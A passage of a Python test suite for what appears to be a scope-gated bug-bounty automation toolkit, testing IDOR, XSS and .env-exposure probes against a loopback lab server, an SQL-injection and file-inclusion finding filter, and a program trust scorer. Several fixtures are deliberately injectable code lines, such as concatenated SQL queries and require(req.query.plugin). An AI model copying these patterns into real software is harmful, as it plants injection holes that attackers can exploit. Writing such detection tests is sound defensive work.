        self.assertEqual(whitebox.advance(run)["phase"], "triage")
        self.assertEqual(whitebox.advance(run)["phase"], "done")
        self.assertFalse(whitebox.advance(run)["ok"])
        self.assertEqual(len(run["approvals"]), 6)
        self.assertEqual(run["approvals"][0]["approver"], "owner")
        status = whitebox.status(run)
        self.assertEqual(status["candidates"], 1)
        self.assertEqual(status["coverage_holes"], 0)

    def test_save_load_and_cli(self):
        out = self.dir / "run.json"
        rc, text, _ = run_main(whitebox.main, [
            "init", "--target", "repo", "--experts", "idor,xss",
            "--out", str(out)])
        self.assertEqual(rc, 0)
        self.assertEqual(json.loads(text)["phase"], "recon")
        rc, text, _ = run_main(whitebox.main, ["status", str(out)])
        self.assertEqual(json.loads(text)["routing_units"], 0)
        rc, text, _ = run_main(whitebox.main, ["coverage", str(out)])
        self.assertTrue(json.loads(text)["ok"])
        rc, text, _ = run_main(whitebox.main,
                               ["advance", str(out),
                                "--approver", "owner"])
        self.assertEqual(json.loads(text)["phase"], "routing")
        self.assertEqual(whitebox.load_run(out)["phase"], "routing")
        saved = whitebox.save_run(whitebox.load_run(out), out)
        self.assertEqual(saved["phase"], "routing")
        # Blocked advance through CLI exits 1 and does not save.
        run = whitebox.load_run(out)
        run["phase"] = "done"
        whitebox.save_run(run, out)
        rc, text, _ = run_main(whitebox.main, ["advance", str(out)])
        self.assertEqual(rc, 1)


# ------------------------------------------------------------------ auto machine
class AutoMachineTests(TmpCase):
    def test_run_tool_real_subprocess(self):
        result = am.run_tool(["-c", "print('hello')"])
        self.assertEqual(result["exit_code"], 0)
        self.assertIn("hello", result["stdout"])

    def test_scope_check_fail_closed(self):
        self.assertFalse(am.scope_check("https://example.com", None)
                         ["in_scope"])
        self.assertFalse(am.scope_check(
            "https://example.com", self.dir / "missing")["in_scope"])
        scope = self.scope()
        self.assertTrue(am.scope_check("https://example.com", scope)
                        ["in_scope"])
        self.assertFalse(am.scope_check("https://evil.test", scope)
                         ["in_scope"])
        bad = self.dir / "bad-scope.txt"
        bad.write_text("!!! not a rule !!!\n")
        verdict = am.scope_check("https://example.com", bad)
        self.assertFalse(verdict["in_scope"])
        self.assertIn("scope invalid", verdict["reason"])

    def test_hunt_wrappers_mocked_run_tool(self):
        scope = self.scope()
        with mock.patch.object(am, "run_tool",
                               return_value={"exit_code": 0,
                                             "stdout": "", "stderr": ""}) as rt:
            result = am.hunt_init("state.json", "https://example.com",
                                  scope, platform="self-hosted",
                                  fee_status="none")
            self.assertTrue(result["ok"])
            args = [str(a) for a in rt.call_args.args[0]]
            self.assertIn("--platform", args)
            self.assertIn("--fee-status", args)
            am.hunt_status("state.json")
            am.hunt_advance("state.json", artifact="a.md", note="n",
                            override_reason="owner said so")
            args = [str(a) for a in rt.call_args.args[0]]
            self.assertIn("--override-reason", args)
            am.validation_gate("f.json", scope)
            am.peer_review("f.json", scope)
            am.probe("POST", "https://example.com/x", scope,
                     allow_mutating=True)
            args = [str(a) for a in rt.call_args.args[0]]
            self.assertIn("--allow-mutating", args)
        refused = am.hunt_init("s", "https://evil.test", scope)
        self.assertFalse(refused["ok"])

    def test_hypothesis_rank_and_dupe_parse(self):
        good = {"exit_code": 0, "stderr": "",
                "stdout": json.dumps({"hypotheses": [{"id": "h1"}]})}
        with mock.patch.object(am, "run_tool", return_value=good):
            self.assertEqual(am.hypothesis_rank("surface.json")
                             ["hypotheses"], [{"id": "h1"}])
        bare = {"exit_code": 0, "stderr": "", "stdout": '[{"id": "h2"}]'}
        with mock.patch.object(am, "run_tool", return_value=bare):
            self.assertEqual(am.hypothesis_rank("s")["hypotheses"],
                             [{"id": "h2"}])
        broken = {"exit_code": 0, "stderr": "", "stdout": "not json"}
        with mock.patch.object(am, "run_tool", return_value=broken):
            self.assertEqual(am.hypothesis_rank("s")["hypotheses"], [])
            self.assertIsNone(am.dupe_predict("q")["dupe"])
        dupe = {"exit_code": 0, "stderr": "",
                "stdout": json.dumps({"band": "weak"})}
        with mock.patch.object(am, "run_tool", return_value=dupe):
            self.assertEqual(am.dupe_predict("q")["dupe"]["band"], "weak")
        failed = {"exit_code": 2, "stderr": "x", "stdout": ""}
        with mock.patch.object(am, "run_tool", return_value=failed):
            self.assertFalse(am.hypothesis_rank("s")["ok"])

    def test_self_learn_review(self):
        with mock.patch.object(am, "REPO", self.dir):
            self.assertEqual(am.self_learn_review()["cards"], [])
            cards = self.dir / "eval" / "self-learn"
            cards.mkdir(parents=True)
            (cards / "cards.json").write_text(json.dumps(
                {"cards": [{"id": i} for i in range(60)]}))
            result = am.self_learn_review()
            self.assertEqual(result["count"], 60)
            self.assertEqual(len(result["cards"]), 50)

    def test_dispatch_mapping_and_files(self):
        workdir = self.dir / "work"
        result = am.dispatch_hypotheses([
            {"title": "IDOR invoices", "class": "broken-access-control"},
            {"title": "GraphQL introspection", "tools": ["graphql"]},
            {"title": "mystery", "class": "unknown-thing"},
            {"title": "bundle", "class": "javascript"},
        ], workdir)
        testers = [d["tester"] for d in result["dispatched"]]
        self.assertEqual(testers, ["idor", "graphql", "idor", "jsast"])
        self.assertTrue((workdir / "dispatch.json").is_file())
        coverage = json.loads((workdir / "coverage.json").read_text())
        self.assertTrue(all(c["status"] == "partial" for c in coverage))
        with mock.patch.object(am, "run_tool",
                               return_value={"exit_code": 0,
                                             "stdout": "[]",
                                             "stderr": ""}):
            lab = am.dispatch_hypotheses(
                [{"title": "bundle", "class": "javascript"}],
                workdir, lab=True)
        if (am.REPO / "labs" / "js-ast" / "obfuscated.js").exists():
            self.assertEqual(lab["dispatched"][0]["status"], "ran")
            self.assertEqual(lab["coverage"][0]["status"], "covered")

    def test_notify_file_and_webhook(self):
        workdir = self.dir / "work"
        with mock.patch.dict(os.environ, {}, clear=True):
            result = am.notify("hello", workdir)
        self.assertEqual(result, {"ok": True, "file": True,
                                  "webhook_sent": False})
        lines = (workdir / "notifications.jsonl").read_text().splitlines()
        self.assertEqual(json.loads(lines[0])["message"], "hello")

        class Resp:
            status = 204

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

        env = {"VULNEXGG_NOTIFY_WEBHOOK": "https://hooks.example.com/x"}
        with mock.patch.dict(os.environ, env), \
                mock.patch.object(am.urllib.request, "urlopen",
                                  return_value=Resp()):
            result = am.notify("ping")
        self.assertTrue(result["webhook_sent"])
        self.assertFalse(result["file"])
        # Plain http webhook is never used.
        with mock.patch.dict(os.environ,
                             {"VULNEXGG_NOTIFY_WEBHOOK":
                              "http://hooks.example.com/x"}):
            self.assertFalse(am.notify("ping")["webhook_sent"])

    def test_report_draft_and_auto_validate(self):
        findings = self.write_json("findings.json", {"findings": [
            {"title": "IDOR", "target": "example.com",
             "impact": "read invoices",
             "negative_control": "99999 is 404"}]})
        workdir = self.dir / "work"
        draft = am.report_draft(findings, workdir)
        self.assertTrue(draft["ok"])
        text = Path(draft["report"]).read_text()
        self.assertIn("Submit is the owner's decision", text)
        self.assertEqual(draft["sha256"],
                         hashlib.sha256(text.encode()).hexdigest())
        ok_tool = {"exit_code": 0, "stdout": "{}", "stderr": ""}
        with mock.patch.object(am, "run_tool", return_value=ok_tool):
            result = am.auto_validate(findings, self.scope(), workdir)
        self.assertTrue(result["ok"])
        self.assertIsNotNone(result["report_draft"])
        self.assertIn("not automated", result["submit"])
        blocked = {"exit_code": 1, "stdout": "", "stderr": "gate"}
        with mock.patch.object(am, "run_tool", return_value=blocked):
            result = am.auto_validate(findings, self.scope(), workdir)
        self.assertFalse(result["ok"])
        self.assertIsNone(result["report_draft"])

    def test_auto_provision_gates(self):
        scope = self.scope()
        self.assertEqual(am.auto_provision(None, scope,
                                           "https://evil.test")["stage"],
                         "scope")
        self.assertEqual(am.auto_provision(None, scope,
                                           "https://example.com")["stage"],
                         "config")
        config = self.write_json("config.json",
                                 {"program_allows_test_accounts": False})
        self.assertEqual(am.auto_provision(config, scope,
                                           "https://example.com")["stage"],
                         "program")
        config.write_text(json.dumps(
            {"program_allows_test_accounts": True}))
        stopped = {"exit_code": 3, "stdout": "", "stderr": "captcha"}
        with mock.patch.object(am, "run_tool", return_value=stopped):
            result = am.auto_provision(config, scope,
                                       "https://example.com")
        self.assertEqual(result["stage"], "owner-action")
        self.assertFalse(result["ok"])
        done = {"exit_code": 0, "stdout": "", "stderr": ""}
        with mock.patch.object(am, "run_tool", return_value=done):
            result = am.auto_provision(config, scope,
                                       "https://example.com")
        self.assertEqual(result["stage"], "provisioned")

    def test_resource_guard(self):
        result = am.resource_guard(self.dir / "work", min_free_mb=1)
        self.assertTrue(result["ok"])
        self.assertGreater(result["free_disk_mb"], 1)
        huge = am.resource_guard(self.dir / "work",
                                 min_free_mb=10 ** 12)
        self.assertFalse(huge["ok"])


# ------------------------------------------------------------------- autonomous
class AutonomousPlanTests(TmpCase):
    def test_threat_model_invariants_lanes(self):
        surface = {"assets": [
            {"id": "v", "kind": "vault", "name": "Vault"},
            {"id": "api", "kind": "endpoint",
             "signals": ["tenant", "idor"]},
            {"id": "g", "kind": "graphql-api"},
            {"id": "r", "kind": "endpoint", "signals": ["race"]},
            {"id": "s", "kind": "spa"},
            {"id": "e", "kind": "env-file"},
            {"id": "plain", "kind": "page"},
        ]}
        model = auto.threat_model("https://example.com", surface)
        self.assertEqual(model["assets"], 7)
        self.assertIn("vault", model["kinds"])
        ledger_rows = auto.invariant_ledger(surface)
        self.assertEqual(len(ledger_rows), 3)
        self.assertTrue(all(r["asset"] == "Vault" for r in ledger_rows))
        lanes = {i["asset"]: i["lane"]
                 for i in auto.plan_intents(surface)}
        self.assertEqual(lanes, {"v": "formal", "api": "idor",
                                 "g": "graphql", "r": "race",
                                 "s": "deep-crawl", "e": "exposure",
                                 "plain": "recon"})

    def test_plan_ranking_coverage_gap(self):
        surface = {"assets": [
            {"id": "low", "value_at_risk": "low"},
            {"id": "crit", "value_at_risk": "critical"},
            {"id": "odd", "value_at_risk": "enormous"},
        ]}
        intents = auto.plan_intents(surface, coverage={"crit": "covered"})
        self.assertEqual(intents[0]["asset"], "crit")
        self.assertEqual(intents[0]["score"], 40)
        self.assertEqual(intents[-1]["asset"], "low")
        default = auto.default_surface("https://example.com/")
        self.assertEqual(len(default["assets"]), 7)
        self.assertTrue(all(a.get("target", "x").startswith(
            "https://example.com") for a in default["assets"]
            if a.get("target")))

    def test_blackboard(self):
        state = {"goal": "g", "facts": [{"intent": "i1", "fact": "f"}],
                 "findings": [{}], "coverage": {"recon": "covered"},
                 "approvals_pending": [], "requests_made": 3,
                 "budget": {"max_requests": 10},
                 "intents": [
                     {"id": "i1", "lane": "recon", "status": "done",
                      "score": 5},
                     {"id": "i2", "lane": "idor", "status": "pending",
                      "score": 30},
                     {"id": "i3", "lane": "xss",
                      "status": "awaiting-approval", "score": 20}]}
        board = auto.blackboard(state)
        self.assertEqual(board["decide"]["next_intent"], "i2")
        self.assertEqual(board["observe"]["facts_by_intent"],
                         {"i1": ["f"]})
        self.assertIn("formal", board["orient"]["coverage_gaps"])
        empty = auto.blackboard({})
        self.assertIsNone(empty["decide"]["next_intent"])

    def test_init_status_report_gates(self):
        scope = self.scope("127.0.0.1\n")
        state_path = self.dir / "auto.json"
        refused = auto.init(state_path, "https://evil.test", scope)
        self.assertFalse(refused["ok"])
        surface = self.write_json("surface.json", {"assets": [
            {"id": "root", "kind": "endpoint", "lane": "recon",
             "target": "http://127.0.0.1/", "value_at_risk": "low"}]})
        result = auto.init(state_path, "http://127.0.0.1", scope,
                           surface=surface, goal="test goal",
                           workdir=self.dir / "work")
        self.assertTrue(result["ok"])
        self.assertEqual(result["invariants"], 0)
        status = auto.status(state_path)
        self.assertEqual(status["status"], "planned")
        self.assertEqual(status["blackboard"]["goal"], "test goal")
        report = auto.report(state_path)
        self.assertFalse(report["ok"])
        self.assertIn("no validated finding", report["reason"])

    def test_report_writes_validated_and_lint_block(self):
        scope = self.scope("127.0.0.1\n")
        state_path = self.dir / "auto.json"
        auto.init(state_path, "http://127.0.0.1", scope,
                  workdir=self.dir / "work")
        (self.dir / "work").mkdir(parents=True, exist_ok=True)
        state = auto.load_state(state_path)
        state["findings"] = [{
            "id": "F-1", "title": "IDOR invoice",
            "target": "http://127.0.0.1/api/users/2",
            "summary": "Account B read account A record.",
            "impact": "Other users records are readable.",
            "steps": ["Request user 2 with no session."],
            "negative_control": "User 99999 returns 404.",
            "evidence": [], "severity_basis": auto.SEVERITY_BASIS,
            "status": "validated"}]
        auto.save_state(state_path, state)
        result = auto.report(state_path, lang="id")
        self.assertTrue(result["ok"], result)
        self.assertTrue(Path(result["reports"][0]["report"]).is_file())
        state["findings"][0]["summary"] = "We delve — notably robust."
        auto.save_state(state_path, state)
        blocked = auto.report(state_path)
        self.assertFalse(blocked["ok"])
        self.assertIn("lint", blocked["reason"])


class AutonomousEngineTests(TmpCase):
    """Engine lanes against a loopback lab server."""

    @classmethod
    def setUpClass(cls):
        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def do_GET(self):
                routes = {
                    "/": (200, '<a href="/api/users/2">u</a> /xss'),
                    "/api/users/2": (200, '{"email": "a@example.com"}'),
                    "/api/users/99999": (404, "missing"),
                    "/xss": (200, "hello <vxg7f3> world"),
                    "/search": (200, "hello &lt;vxg7f3&gt; world"),
                    "/.env": (200, "APP_ENV=prod\nDB_HOST=db"),
                    "/.env-missing-vxg": (404, "missing"),
                    "/clean": (200, "nothing here"),
                }
                from urllib.parse import urlsplit
                status, body = routes.get(urlsplit(self.path).path,
                                          (404, "missing"))
                data = body.encode()
                self.send_response(status)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

        cls.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        cls.base = f"http://127.0.0.1:{cls.server.server_address[1]}"
        cls.thread = threading.Thread(target=cls.server.serve_forever,
                                      daemon=True)
        cls.thread.start()

    @classmethod
    def tearDownClass(cls):
        cls.server.shutdown()
        cls.server.server_close()

    def make_engine(self, budget=None):
        scope = self.scope("127.0.0.1\n")
        state_path = self.dir / "auto.json"
        auto.init(state_path, self.base, scope,
                  workdir=self.dir / "work",
                  budget=budget or {"rate_per_sec": 1000})
        state = auto.load_state(state_path)
        return auto.Engine(state, state_path), state_path

    def intent(self, lane, target, asset="a"):
        return {"id": f"intent-{asset}", "asset": asset, "lane": lane,
                "title": lane, "target": target, "status": "pending",
                "score": 10}

    def test_get_scope_budget_and_http_error(self):
        engine, _ = self.make_engine()
        blocked = engine.get("https://evil.test/x")
        self.assertTrue(blocked["blocked"])
        ok = engine.get(self.base + "/clean")
        self.assertEqual(ok["status"], 200)
        self.assertIn("packet_hash", ok)
        missing = engine.get(self.base + "/nope")
        self.assertEqual(missing["status"], 404)
        engine.state["requests_made"] = 10 ** 6
        spent = engine.get(self.base + "/clean")
        self.assertEqual(spent["reason"], "budget exhausted")
        self.assertFalse(engine.budget_left())

    def test_get_network_error(self):
        engine, _ = self.make_engine()
        with mock.patch.object(auto.urllib.request, "urlopen",
                               side_effect=OSError("refused")):
            result = engine.get(self.base + "/clean")
        self.assertIn("refused", result["error"])

    def test_lanes_find_candidates(self):
        engine, _ = self.make_engine()
        cases = [
            ("recon", self.base + "/", "done"),
            ("idor", self.base + "/api/users/2", "done"),
            ("xss", self.base + "/xss", "done"),
            ("exposure", self.base + "/.env", "done"),
        ]
        for lane, target, expected in cases:
            status, note = engine.run_intent(
                self.intent(lane, target, asset=lane))
            self.assertEqual(status, expected, (lane, note))
        titles = [f["title"] for f in engine.state["findings"]]
        self.assertEqual(len(titles), 3)
        self.assertTrue(all(f["negative_control"]
                            for f in engine.state["findings"]))
        self.assertTrue((engine.workdir / "packets.jsonl").is_file())

    def test_lanes_no_candidate_and_blocked(self):
        engine, _ = self.make_engine()
        status, note = engine.run_intent(
            self.intent("idor", self.base + "/clean", asset="i"))
        self.assertEqual(status, "done")
        self.assertIn("no candidate", note)
        status, note = engine.run_intent(
            self.intent("xss", self.base + "/clean", asset="x"))
        self.assertIn("no candidate", note)
        status, note = engine.run_intent(
            self.intent("exposure", self.base + "/clean", asset="e"))
        self.assertIn("no candidate", note)
        status, _ = engine.run_intent(
            self.intent("recon", "https://evil.test/", asset="r"))
        self.assertEqual(status, "blocked")
        self.assertEqual(engine.state["findings"], [])

    def test_mutating_lane_held_and_dispatch_lanes(self):
        engine, _ = self.make_engine()
        status, note = engine.run_intent(
            self.intent("race", self.base + "/coupon", asset="race"))
        self.assertEqual(status, "awaiting-approval")
        self.assertEqual(len(engine.state["approvals_pending"]), 1)
        engine.state["approve_mutating"] = True
        with mock.patch.object(auto.am, "dispatch_hypotheses",
                               return_value={"ok": True}) as dispatch:
            status, _ = engine.run_intent(
                self.intent("graphql", self.base + "/graphql",
                            asset="g"))
            self.assertEqual(status, "done")
            status, note = engine.lane_formal(
                self.intent("formal", "", asset="vault"))
            self.assertEqual(status, "done")
        self.assertEqual(dispatch.call_count, 2)

    def test_lane_failure_mints_aha_once(self):
        engine, _ = self.make_engine()
        with mock.patch.object(engine, "lane_recon",
                               side_effect=RuntimeError("boom")):
            # run_intent builds its handler map from bound methods at
            # call time, so the patched lane is the one that runs.
            status, note = engine.run_intent(
                self.intent("recon", self.base + "/", asset="r"))
        self.assertEqual((status, note), ("failed", "boom"))
        engine.aha({"id": "x", "lane": "recon"}, "same lesson")
        engine.aha({"id": "y", "lane": "recon"}, "same lesson")
        lessons = [c["lesson"] for c in engine.state["aha_cards"]]
        self.assertEqual(lessons.count("same lesson"), 1)

    def test_lane_jsast(self):
        engine, _ = self.make_engine()
        bundle = auto.REPO / "labs" / "js-ast" / "obfuscated.js"
        with mock.patch.object(auto.am, "run_tool",
                               return_value={"exit_code": 0,
                                             "stdout": "[]",
                                             "stderr": ""}):
            status, _ = engine.lane_jsast(
                self.intent("jsast", "", asset="bundle"))
        self.assertEqual(status, "done" if bundle.exists() else "blocked")

    def test_validate_findings_no_candidates(self):
        engine, _ = self.make_engine()
        self.assertEqual(engine.validate_findings(),
                         {"ok": True, "note": "no candidates"})

    def test_validate_findings_full_mocked_gates(self):
        engine, _ = self.make_engine()
        intent = self.intent("idor", self.base + "/api/users/2",
                             asset="idor")
        engine.run_intent(intent)
        self.assertEqual(len(engine.state["findings"]), 1)
        dupe = {"ok": True, "dupe": {"neighbours": [{"id": "old-1"}],
                                     "top_score": 0.4, "band": "weak"}}
        validate = {"ok": True,
                    "validation_gate": {"exit_code": 0},
                    "peer_review": {"exit_code": 0},
                    "submit": "owner decision; not automated"}
        with mock.patch.object(auto.am, "dupe_predict",
                               return_value=dupe), \
                mock.patch.object(auto.am, "auto_validate",
                                  return_value=validate):
            result = engine.validate_findings()
        self.assertTrue(result["ok"])
        finding = engine.state["findings"][0]
        self.assertEqual(finding["status"], "validated")
        self.assertTrue(finding["independent_reproduction"])
        self.assertEqual(finding["dupe_check"]["neighbours"], ["old-1"])
        self.assertTrue(finding["evidence_hashes"])

    def test_run_resume_and_budget_break(self):
        engine, state_path = self.make_engine()
        engine.state["intents"] = [
            {**self.intent("recon", self.base + "/", asset="root"),
             "status": "done"},
            self.intent("idor", self.base + "/clean", asset="user"),
        ]
        engine.state["validation"] = {"ok": True}
        result = engine.run()
        self.assertEqual(result["status"], "complete")
        self.assertEqual(result["intents"][0][2], "done")
        self.assertTrue(Path(engine.state["dashboard"]["dashboard"])
                        .is_file())
        # Budget spent before first pending intent: break + aha card.
        engine2, _ = self.make_engine()
        engine2.state["requests_made"] = 10 ** 6
        engine2.state["intents"] = [
            self.intent("recon", self.base + "/", asset="root")]
        result = engine2.run()
        self.assertEqual(result["intents"][0][2], "pending")
        self.assertTrue(engine2.state["aha_cards"])

    def test_run_function_and_cli(self):
        scope = self.scope("127.0.0.1\n")
        state_path = self.dir / "auto.json"
        rc, out, _ = run_main(auto.main, [
            "init", "--state", str(state_path), "--target", self.base,
            "--scope", str(scope), "--workdir", str(self.dir / "work"),
            "--goal", "cli goal"])
        self.assertEqual(rc, 0)
        self.assertTrue(json.loads(out)["ok"])
        rc, out, _ = run_main(auto.main,
                              ["status", "--state", str(state_path)])
        self.assertEqual(json.loads(out)["status"], "planned")
        rc, out, _ = run_main(auto.main,
                              ["report", "--state", str(state_path)])
        self.assertEqual(rc, 1)
        self.assertTrue((self.dir / "auto.events.jsonl").is_file())
        # approve-mutating flips held intents back to pending, then the
        # engine runs with lanes mocked at the dispatch boundary.
        state = auto.load_state(state_path)
        state["intents"] = [{**self.intent("race", self.base + "/coupon",
                                           asset="race"),
                             "status": "awaiting-approval"}]
        state["approvals_pending"] = [{"intent": "intent-race"}]
        auto.save_state(state_path, state)
        with mock.patch.object(auto.am, "dispatch_hypotheses",
                               return_value={"ok": True}):
            result = auto.run(state_path, approve_mutating=True)
        self.assertEqual(result["status"], "complete")
        self.assertEqual(result["approvals_pending"], [])
        # Broken scope file at run time fails closed.
        state = auto.load_state(state_path)
        state["scope_file"] = str(self.dir / "missing-scope.txt")
        auto.save_state(state_path, state)
        refused = auto.run(state_path)
        self.assertFalse(refused["ok"])
        self.assertIn("scope invalid", refused["reason"])


# ------------------------------------------------------------ blitzstrike filter
class BlitzstrikeFilterTests(TmpCase):
    def test_is_lfi_variants(self):
        self.assertTrue(blitz.is_lfi({"type": "Local file inclusion"}))
        self.assertTrue(blitz.is_lfi({"sink": "path_confusion"}))
        self.assertTrue(blitz.is_lfi({"category": "LFI"}))
        self.assertFalse(blitz.is_lfi({"type": "sql_injection"}))
        self.assertFalse(blitz.is_lfi({}))

    def test_is_static_require(self):
        for line in ("const e = require('express');",
                     "require('./config')",
                     "require_once __DIR__ . '/lib.php';",
                     "include 'header.php';"):
            self.assertTrue(blitz.is_static_require(line), line)
        for line in (None, "", "require(req.query.plugin)",
                     "require('./' + name)", "include($page)",
                     "const x = compute();",
                     "require($_GET['p'])"):
            self.assertFalse(blitz.is_static_require(line), line)

    def test_source_line_cache_and_bounds(self):
        src = self.dir / "app.js"
        src.write_text("line one\nline two\n")
        cache = {}
        self.assertEqual(blitz.source_line(
            {"file": str(src), "line": 2}, cache), "line two")
        self.assertIsNone(blitz.source_line(
            {"file": str(src), "line": 99}, cache))
        self.assertIsNone(blitz.source_line({"line": 1}, cache))
        self.assertIsNone(blitz.source_line(
            {"file": str(src), "line": "2"}, cache))
        self.assertIsNone(blitz.source_line(
            {"path": str(self.dir / "gone.js"), "line": 1}, cache))

    def test_extract_findings_shapes(self):
        findings, shape = blitz.extract_findings([{"a": 1}, "junk"])
        self.assertEqual((len(findings), shape), (1, "list"))
        findings, shape = blitz.extract_findings({"sinks": [{"a": 1}]})
        self.assertEqual(shape, "blitz_scan.sinks")
        findings, shape = blitz.extract_findings({"per_file": [
            {"file": "a.js", "findings": [{"type": "x"}]}]})
        self.assertEqual(findings[0]["file"], "a.js")
        self.assertEqual(shape, "review_harness.per_file")
        for key in ("findings", "results"):
            findings, shape = blitz.extract_findings({key: [{"a": 1}]})
            self.assertEqual(shape, key)
        envelope = {"result": {"content": [
            {"type": "text", "text": "not json"},
            {"type": "text",
             "text": json.dumps({"sinks": [{"a": 1}]})}]}}
        findings, shape = blitz.extract_findings(envelope)
        self.assertEqual(shape, "blitz_scan.sinks")
        with self.assertRaisesRegex(ValueError, "unrecognized"):
            blitz.extract_findings({"what": 1})
        with self.assertRaisesRegex(ValueError, "unrecognized"):
            blitz.extract_findings(42)

    def test_concat_is_sql(self):
        self.assertTrue(blitz.concat_is_sql(
            '"SELECT * FROM users WHERE id = " + req.query.id', set()))
        self.assertTrue(blitz.concat_is_sql(
            "`SELECT * FROM users WHERE id = ${id}`", set()))
        self.assertFalse(blitz.concat_is_sql(
            "`SELECT * FROM users WHERE id = ${parseInt(id)}`", set()))
        self.assertFalse(blitz.concat_is_sql(
            '"SELECT * FROM users WHERE id = " + safeId', {"safeId"}))
        self.assertFalse(blitz.concat_is_sql(
            '"hello " + name', set()))
        self.assertFalse(blitz.concat_is_sql(
            '"SELECT * FROM users WHERE id = ?"', set()))
        self.assertTrue(blitz._expr_sanitized("parseInt(x)", set()))
        self.assertTrue(blitz._expr_sanitized("safeId)", {"safeId"}))
        self.assertFalse(blitz._expr_sanitized("safeId + other",
                                               {"safeId"}))

    def test_scan_js_sqli_patterns(self):
        root = self.dir / "src"
        (root / "node_modules").mkdir(parents=True)
        (root / "node_modules" / "skip.js").write_text(
            'db.query("SELECT * FROM t WHERE id=" + x);\n')
        (root / "a.js").write_text(
            "const q = \"SELECT * FROM users WHERE id = \" + req.query.id;\n"
            "db.query(q);\n"
            "const safe = parseInt(req.query.id);\n"
            "db.query(\"SELECT * FROM users WHERE id = \" + safe);\n"
            "db.query(\"SELECT * FROM users WHERE name = '\" + name + \"'\");\n")
        (root / "b.ts").write_text(
            "let q = 'SELECT * FROM t WHERE x = 1';\n"
            "q += req.body.id;\n"
            "pool.execute(q);\n"
            "db.query('SELECT * FROM t WHERE id = ?', [id]);\n")
        (root / "c.txt").write_text(
            'db.query("SELECT * FROM t WHERE id=" + x);\n')
        findings = blitz.scan_js_sqli(root)
        self.assertEqual(len(findings), 3, findings)
        self.assertTrue(all(f["added_by"] == "blitzstrike_filter"
                            for f in findings))
        single = blitz.scan_js_sqli(root / "a.js")
        self.assertEqual(len(single), 2)

    def test_main_suppress_add_dedupe_and_errors(self):
        src = self.dir / "app.js"
        src.write_text("const e = require('express');\n"
                       "const p = require(req.query.plugin);\n"
                       "db.query(\"SELECT * FROM t WHERE id=\" + id);\n")
        payload = {"sinks": [
            {"type": "Local file inclusion", "file": str(src), "line": 1},
            {"type": "Local file inclusion", "file": str(src), "line": 2},
            {"type": "sql_injection", "file": str(src), "line": 3},
        ]}
        inp = self.write_json("blitz.json", payload)
        out = self.dir / "filtered.json"
        rc, text, err = run_main(blitz.main, [
            str(inp), "--source-root", str(src), "--out", str(out)])
        self.assertEqual(rc, 0)
        doc = json.loads(out.read_text())
        # Static require suppressed, dynamic kept, SQLi already present
        # at line 3 so not duplicated.
        self.assertEqual(doc["summary"]["suppressed_static_require_lfi"], 1)
        self.assertEqual(doc["summary"]["added_js_sqli"], 0)
        self.assertEqual(doc["summary"]["output_findings"], 2)
        self.assertIn("suppressed_static_require_lfi=1", err)
        # Without the pre-existing SQLi finding it gets added.
        payload["sinks"] = payload["sinks"][:2]
        inp.write_text(json.dumps(payload))
        rc, text, _ = run_main(blitz.main, [
            str(inp), "--source-root", str(self.dir), "--json"])
        doc = json.loads(text)
        self.assertEqual(doc["summary"]["added_js_sqli"], 1)
        # stdin input.
        with mock.patch.object(sys, "stdin",
                               io.StringIO(json.dumps([{"type": "x"}]))):
            rc, text, _ = run_main(blitz.main, ["-"])
        self.assertEqual(json.loads(text)["input_shape"], "list")
        rc, _, _ = run_main(blitz.main, [str(self.dir / "missing.json")])
        self.assertEqual(rc, 2)
        rc, _, _ = run_main(blitz.main, [
            str(inp), "--source-root", str(self.dir / "gone")])
        self.assertEqual(rc, 2)
        rc, _, _ = run_main(blitz.main, [
            str(inp), "--out", str(self.dir / "gone" / "out.json")])
        self.assertEqual(rc, 2)


# --------------------------------------------------------------- program trust
class ProgramTrustTests(TmpCase):
    def test_examples_and_bands(self):
        results = {n: trust.score_program(s)
                   for n, s in trust.EXAMPLES.items()}
        self.assertEqual(results["platform_program"]["score"], 100.0)
        self.assertEqual(results["platform_program"]["band"], "trusted")
        self.assertEqual(results["platform_program"]
                         ["missing_evidence"], [])
        self.assertIn(results["small_self_hosted"]["band"],
                      ("high_risk_timebox", "skip"))
        unknown = trust.score_program({})
        self.assertEqual(unknown["score"], 25.0)
        self.assertIn("referee", unknown["missing_evidence"])
        self.assertIn("fee", unknown["missing_evidence"])
        self.assertIn("kyc", unknown["missing_evidence"])

    def test_fee_gate_and_kyc_penalty(self):
        signals = dict(trust.EXAMPLES["platform_program"], fee="fee")
        result = trust.score_program(signals)
        self.assertEqual(result["band"], "skip_fee_gate")
        self.assertTrue(any(f.startswith("fee_gate")
                            for f in result["flags"]))
        signals = dict(trust.EXAMPLES["platform_program"], kyc="upfront")
        result = trust.score_program(signals)
        self.assertEqual(result["score"], 95.0)
        self.assertTrue(any("kyc_upfront" in f for f in result["flags"]))

    def test_self_hosted_flags(self):
        result = trust.score_program({
            "hosting": "self_hosted", "referee": "none",
            "payout_history": "none", "escrow": "none",
            "triager_identity": "anonymous",
            "dup_close_pattern": "abusive",
            "response_behavior": "silent", "fee": "none",
            "kyc": "none", "program_age_months": 1})
        flags = " ".join(result["flags"])
        for needle in ("self_hosted_no_referee",
                       "self_hosted_unproven_payer",
                       "anonymous_triager", "dup_close_abuse",
                       "silent_triage"):
            self.assertIn(needle, flags)
        self.assertEqual(result["band"], "skip")

    def test_age_points_and_validation(self):
        self.assertEqual(trust._age_points(None), (1.5, True))
        self.assertEqual(trust._age_points(24), (6.0, False))
        self.assertEqual(trust._age_points(12), (4.5, False))
        self.assertEqual(trust._age_points(6), (3.0, False))
        self.assertAlmostEqual(trust._age_points(3)[0], 1.8)
        self.assertAlmostEqual(trust._age_points(1)[0], 0.6)
        for bad in ("nope", {"hosting": "moon"},
                    {"referee": "cousin"}, {"fee": "maybe"},
                    {"kyc": "retina"}):
            with self.assertRaises(ValueError):
                trust.score_program(bad)

    def test_mid_bands(self):
        base = dict(trust.EXAMPLES["large_self_hosted"])
        result = trust.score_program(base)
        self.assertIn(result["band"], ("trusted", "proceed_eyes_open"))
        weaker = dict(base, payout_history="public_claimed",
                      escrow="none", dup_close_pattern="opaque",
                      reward_table="vague_up_to",
                      response_behavior="slow")
        result = trust.score_program(weaker)
        self.assertIn(result["band"],
                      ("proceed_eyes_open", "high_risk_timebox"))

    def test_cli(self):
        rc, out, _ = run_main(trust.main, [])
        self.assertEqual(rc, 0)
        self.assertIn("Program trust scorer", out)
